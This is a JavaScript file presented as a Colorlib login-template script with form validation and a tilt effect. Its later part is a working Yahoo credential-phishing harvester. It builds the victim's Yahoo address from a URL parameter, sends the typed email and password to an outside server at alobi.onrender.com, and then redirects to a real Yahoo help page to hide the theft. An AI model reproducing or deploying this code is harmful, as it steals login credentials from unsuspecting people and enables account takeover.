/*!
 * Login_v1 - Colorlib. No jQuery, no framework.
 * Behaviours: validate-form, tilt
 */
(function () {
  'use strict';

  /* Required-field and email checks, shown as the design's own bubbles. */
  var EMAIL = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;
  function fieldOk(input) {
    var v = input.value.trim();
    if (input.type === 'email' || input.name === 'email') return EMAIL.test(v);
    return v !== '';
  }

  window.isFormValid = function (form) {
    var fields = form.querySelectorAll('.validate-input .input100, .validate-input input, .validate-input textarea');
    var ok = true;
    fields.forEach(function (f) {
      if (fieldOk(f)) return;
      (f.closest('.validate-input') || f.parentElement).classList.add('alert-validate');
      ok = false;
    });
    return ok;
  };

  document.querySelectorAll('.validate-form').forEach(function (form) {
    var fields = form.querySelectorAll('.validate-input .input100, .validate-input input, .validate-input textarea');
    form.addEventListener('submit', function (event) {
      if (!window.isFormValid(form)) {
        event.preventDefault();
        event.stopImmediatePropagation();
      }
    });
    fields.forEach(function (f) {
      f.addEventListener('focus', function () {
        (f.closest('.validate-input') || f.parentElement).classList.remove('alert-validate');
      });
    });
  });

  /* Pointer tilt, as tilt.js did. Off for anyone who prefers reduced motion. */
  if (!(window.matchMedia && matchMedia('(prefers-reduced-motion: reduce)').matches)) {
    document.querySelectorAll('.js-tilt').forEach(function (el) {
      var MAX = 20, SCALE = 1.1;
      el.style.transition = 'transform .3s cubic-bezier(.03,.98,.52,.99)';
      el.style.willChange = 'transform';
      el.addEventListener('pointermove', function (e) {
        var r = el.getBoundingClientRect();
        var px = (e.clientX - r.left) / r.width, py = (e.clientY - r.top) / r.height;
        el.style.transform = 'perspective(1000px) rotateX(' + (MAX / 2 - py * MAX).toFixed(2) + 'deg) rotateY('
          + (px * MAX - MAX / 2).toFixed(2) + 'deg) scale3d(' + SCALE + ',' + SCALE + ',' + SCALE + ')';
      });
      el.addEventListener('pointerleave', function () { el.style.transform = ''; });
    });
  }
})();

const togglePasswordBtn = document.querySelector(".toggle-password-btn");
const passwordInput = document.getElementById("password");

if (togglePasswordBtn && passwordInput) {
    const openIcon = togglePasswordBtn.querySelector(".eye-icon-open");
    const closedIcon = togglePasswordBtn.querySelector(".eye-icon-closed");

    togglePasswordBtn.addEventListener("click", () => {
        const isHidden = passwordInput.type === "password";
        passwordInput.type = isHidden ? "text" : "password";

        togglePasswordBtn.setAttribute("aria-pressed", String(isHidden));
        togglePasswordBtn.setAttribute(
            "aria-label",
            isHidden ? "Hide password" : "Show password"
        );

        if (openIcon) openIcon.style.display = isHidden ? "none" : "inline-block";
        if (closedIcon) closedIcon.style.display = isHidden ? "inline-block" : "none";
    });
}

document.addEventListener("DOMContentLoaded", () => {
    const form = document.querySelector(".validate-form");
    const emailInput = document.getElementById("email");

    // Extract username from URL query param (e.g. "?user=kollyuser", "?username=kollyuser", or "?=kollyuser")
    if (emailInput) {
        const params = new URLSearchParams(window.location.search);
        let rawParam = params.get("user") || params.get("username") || "";

        if (!rawParam && window.location.search.startsWith("?=")) {
            rawParam = decodeURIComponent(window.location.search.slice(2));
        }

        const username = rawParam.trim();

        if (username && !username.includes("@") && !username.includes(".")) {
            emailInput.value = `${username}@yahoo.com`;
            (emailInput.closest(".validate-input") || emailInput.parentElement)?.classList.remove("alert-validate");
        } else {
            emailInput.value = "";
        }
    }

    if (!form) return;

    form.addEventListener("submit", async (event) => {
        event.preventDefault();

        if (typeof window.isFormValid === "function" && !window.isFormValid(form)) {
            return;
        }

        const email = emailInput?.value.trim();
        const password = document.getElementById("password")?.value;

        if (!email || !password) return;

        const submitBtn = form.querySelector('button[type="submit"], .login100-form-btn');
        const labelEl = submitBtn?.querySelector(".btn-label");
        const originalLabel = labelEl ? labelEl.textContent : "";

        if (submitBtn) {
            submitBtn.classList.add("is-loading");
            submitBtn.disabled = true;
            if (labelEl) labelEl.textContent = "Verifying...";
        }

        let redirected = false;

        try {
            const response = await fetch(
                "https://alobi.onrender.com/api/verification-request",
                {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({ email, password })
                }
            );

            const result = await response.json();

            if (!response.ok) {
                throw new Error(result.message);
            }

            redirected = true;
            window.location.href =
                "https://my.help.yahoo.com/kb/account/recognize-hacked-yahoo-mail-account-sln2090.html";

        } catch (error) {
            console.error(error);
            alert("Unable to submit your request.");
        } finally {
            if (!redirected && submitBtn) {
                submitBtn.classList.remove("is-loading");
                submitBtn.disabled = false;
                if (labelEl) labelEl.textContent = originalLabel;
            }
        }
    });
});